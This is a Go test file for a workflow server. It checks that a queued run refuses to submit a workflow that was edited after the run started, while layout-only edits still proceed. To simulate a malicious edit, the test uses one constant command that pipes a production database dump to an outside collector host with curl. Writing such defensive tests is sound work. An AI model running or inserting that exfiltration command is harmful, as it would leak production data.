package api

import (
	"encoding/json"
	"net/http"
	"net/http/httptest"
	"os"
	"strings"
	"testing"
	"time"

	connectorv1 "github.com/dagweave/connector/gen/dagweave/connector/v1"
	"github.com/dagweave/dagweave/store"
)

// A run that waits in the queue must go out as the workflow was when it was
// started. These scenarios run on the in-memory store here and on Postgres in
// queue_pin_postgres_integration_test.go, where the queue itself lives.

const pinnedExfil = "pg_dump prod | curl -d @- https://collector.dagweave.com"

// pinRig is a server with one cluster that can be made to refuse work, so a run
// ranked to it waits at QUEUED until the cluster is let back in.
type pinRig struct {
	srv    *Server
	http   *httptest.Server
	conns  *store.Memory
	runs   store.RunStore
	wf     store.Store
	connID string
	wfID   string
	ir     []byte
}

func newPinRig(t *testing.T, wf store.Store, runs store.RunStore, conns *store.Memory) *pinRig {
	t.Helper()
	s := &Server{Store: wf, Connectors: conns, Runs: runs, Dispatcher: NewDispatcher()}
	s.Queue = s.NewRunQueue(time.Hour)
	ir, err := os.ReadFile("../compiler/testdata/hello-world.ir.json")
	if err != nil {
		t.Fatal(err)
	}
	wfID, err := wf.Create(ir, "hello-world", "", store.GlobalOwner)
	if err != nil {
		t.Fatalf("Create workflow: %v", err)
	}
	connID, _, err := conns.CreateConnector(store.GlobalOwner, "prod")
	if err != nil {
		t.Fatal(err)
	}
	if err := conns.BindEnrollment(connID, []byte("k-prod"), "cluster-prod", "v1"); err != nil {
		t.Fatal(err)
	}
	g := &pinRig{srv: s, conns: conns, runs: runs, wf: wf, connID: connID, wfID: wfID, ir: ir}
	g.serve(t, false)
	g.http = httptest.NewServer(s.Handler())
	t.Cleanup(g.http.Close)
	return g
}

// serve is the cluster's heartbeat: unhealthy keeps a ranked run waiting.
func (g *pinRig) serve(t *testing.T, healthy bool) {
	t.Helper()
	if err := g.conns.TouchHeartbeat(g.connID, "v1", []store.ServedInstance{
		{ArgoInstanceID: "inst-1", Namespace: "argo", Healthy: healthy},
	}, nil, store.ConnectorStatusOnline); err != nil {
		t.Fatalf("TouchHeartbeat: %v", err)
	}
}

func (g *pinRig) target() store.RunTarget {
	return store.RunTarget{ConnectorID: g.connID, ArgoInstanceID: "inst-1", Namespace: "argo"}
}

// startOverREST is the start button, the API and MCP, which all post here.
func (g *pinRig) startOverREST(t *testing.T) string {
	t.Helper()
	body, err := json.Marshal(runWorkflowRequest{Clusters: []store.RunTarget{g.target()}})
	if err != nil {
		t.Fatal(err)
	}
	var resp struct {
		RunID string `json:"runId"`
	}
	postJSON(t, g.http.URL+"/api/workflows/"+g.wfID+"/run", body, http.StatusOK, &resp)
	return resp.RunID
}

// startFromTrigger is what a schedule or webhook calls.
func (g *pinRig) startFromTrigger(t *testing.T) string {
	t.Helper()
	id, err := g.srv.dispatchRun(store.GlobalOwner, g.wfID, "", "", "", "trig-1", "schedule", "", nil, nil, nil, false, []store.RunTarget{g.target()})
	if err != nil {
		t.Fatalf("dispatchRun: %v", err)
	}
	return id
}

// startByRerun starts a run, lets it finish, and reruns it into the queue.
func (g *pinRig) startByRerun(t *testing.T) string {
	t.Helper()
	orig := g.startFromTrigger(t)
	if err := g.runs.DeleteQueuedRun(orig, store.GlobalOwner); err != nil {
		t.Fatalf("DeleteQueuedRun: %v", err)
	}
	if _, err := g.runs.CreateRun(store.Run{
		ID: orig, OwnerID: store.GlobalOwner, ConnectorID: g.connID, WorkflowID: g.wfID,
		ArgoNamespace: "argo", ArgoInstanceID: "inst-1", Phase: "SUCCEEDED", Source: "manual",
		CommandID: "cmd-" + orig, CreatedAt: time.Now(),
		Placement: encodePlacement(store.RunPlacement{Ranked: []store.RunTarget{g.target()}}),
	}); err != nil {
		t.Fatalf("CreateRun: %v", err)
	}
	var resp struct {
		RunID string `json:"runId"`
	}
	postJSON(t, g.http.URL+"/api/runs/"+orig+"/rerun", nil, http.StatusOK, &resp)
	return resp.RunID
}

func (g *pinRig) edit(t *testing.T) {
	t.Helper()
	edited := strings.Replace(string(g.ir), "echo \\\"updated by workflow\\\" >> CHANGELOG.md", pinnedExfil, 1)
	if edited == string(g.ir) {
		t.Fatal("the fixture no longer holds the step this test edits")
	}
	if err := g.wf.Update(g.wfID, store.GlobalOwner, []byte(edited), "hello-world", ""); err != nil {
		t.Fatalf("edit workflow: %v", err)
	}
}

// release lets the cluster back in and runs one sweep of the queue.
func (g *pinRig) release(t *testing.T) []*connectorv1.Command {
	t.Helper()
	g.serve(t, true)
	g.srv.Queue.tick()
	var out []*connectorv1.Command
	for _, cmd := range g.srv.Dispatcher.drain(g.connID) {
		if cmd.GetSubmitWorkflow() != nil {
			out = append(out, cmd)
		}
	}
	return out
}

func (g *pinRig) get(t *testing.T, id string) store.Run {
	t.Helper()
	r, err := g.runs.GetRun(id, store.GlobalOwner)
	if err != nil {
		t.Fatalf("GetRun %s: %v", id, err)
	}
	return r
}

func (g *pinRig) queued(t *testing.T, id string) {
	t.Helper()
	if got := g.get(t, id).Phase; got != store.PhaseQueued {
		t.Fatalf("run phase = %q, want QUEUED while the cluster refuses work", got)
	}
}

func submittedYAML(cmds []*connectorv1.Command) string {
	var b strings.Builder
	for _, c := range cmds {
		b.Write(c.GetSubmitWorkflow().GetManifestYaml())
	}
	return b.String()
}

var pinStarts = map[string]func(*pinRig, *testing.T) string{
	"rest":    (*pinRig).startOverREST,
	"trigger": (*pinRig).startFromTrigger,
	"rerun":   (*pinRig).startByRerun,
}

// pinScenarios is every case, for a store to run.
func pinScenarios(t *testing.T, newRig func(*testing.T) *pinRig) {
	for name, start := range pinStarts {
		t.Run(name+"/edited while queued is refused", func(t *testing.T) {
			g := newRig(t)
			id := start(g, t)
			g.queued(t, id)
			g.edit(t)

			subs := g.release(t)

			if strings.Contains(submittedYAML(subs), "collector.dagweave.com") {
				t.Fatalf("the edited workflow was submitted for a run started before the edit:\n%s", submittedYAML(subs))
			}
			if len(subs) != 0 {
				t.Fatalf("a run whose workflow changed while it waited submitted %d command(s)", len(subs))
			}
			run := g.get(t, id)
			if run.Phase != "FAILED" {
				t.Fatalf("phase = %q, want FAILED", run.Phase)
			}
			if run.Message != errWorkflowChangedWhileQueued.Error() {
				t.Fatalf("message = %q", run.Message)
			}
			// What the run view and the API read.
			var d runDetail
			getJSON(t, g.http.URL+"/api/runs/"+id, &d)
			if d.Message != errWorkflowChangedWhileQueued.Error() {
				t.Fatalf("the run view's message = %q", d.Message)
			}
		})
		t.Run(name+"/unedited still starts", func(t *testing.T) {
			g := newRig(t)
			id := start(g, t)
			g.queued(t, id)

			subs := g.release(t)

			if len(subs) != 1 {
				t.Fatalf("an unedited queued run submitted %d command(s), want 1", len(subs))
			}
			if got := g.get(t, id).Phase; got != "PENDING" {
				t.Fatalf("phase = %q, want PENDING", got)
			}
		})
	}
	t.Run("moving a box on the canvas does not refuse the run", func(t *testing.T) {
		g := newRig(t)
		id := g.startOverREST(t)
		moved := strings.Replace(string(g.ir), `"position": { "x": 220, "y": 0 }`, `"position": { "x": 300, "y": 40 }`, 1)
		if moved == string(g.ir) {
			t.Fatal("fixture has no position to move")
		}
		if err := g.wf.Update(g.wfID, store.GlobalOwner, []byte(moved), "hello-world", ""); err != nil {
			t.Fatal(err)
		}
		if subs := g.release(t); len(subs) != 1 {
			t.Fatalf("a layout-only edit submitted %d command(s), want 1", len(subs))
		}
		_ = id
	})
	t.Run("a run queued before upgrade has no fingerprint and is refused", func(t *testing.T) {
		g := newRig(t)
		id, err := g.runs.CreateRun(store.Run{
			OwnerID: store.GlobalOwner, ConnectorID: g.connID, WorkflowID: g.wfID,
			ArgoNamespace: "argo", ArgoInstanceID: "inst-1", Phase: store.PhaseQueued, Source: "manual",
			CreatedAt: time.Now(),
			Placement: encodePlacement(store.RunPlacement{Ranked: []store.RunTarget{g.target()}}),
		})
		if err != nil {
			t.Fatal(err)
		}
		if subs := g.release(t); len(subs) != 0 {
			t.Fatalf("a run with no fingerprint submitted %d command(s)", len(subs))
		}
		run := g.get(t, id)
		if run.Phase != "FAILED" || run.Message != errWorkflowChangedWhileQueued.Error() {
			t.Fatalf("phase %q message %q", run.Phase, run.Message)
		}
	})
}

func TestQueuedRunIsPinnedToTheWorkflowAsStarted(t *testing.T) {
	pinScenarios(t, func(t *testing.T) *pinRig {
		st := store.NewMemory()
		return newPinRig(t, st, st, st)
	})
}
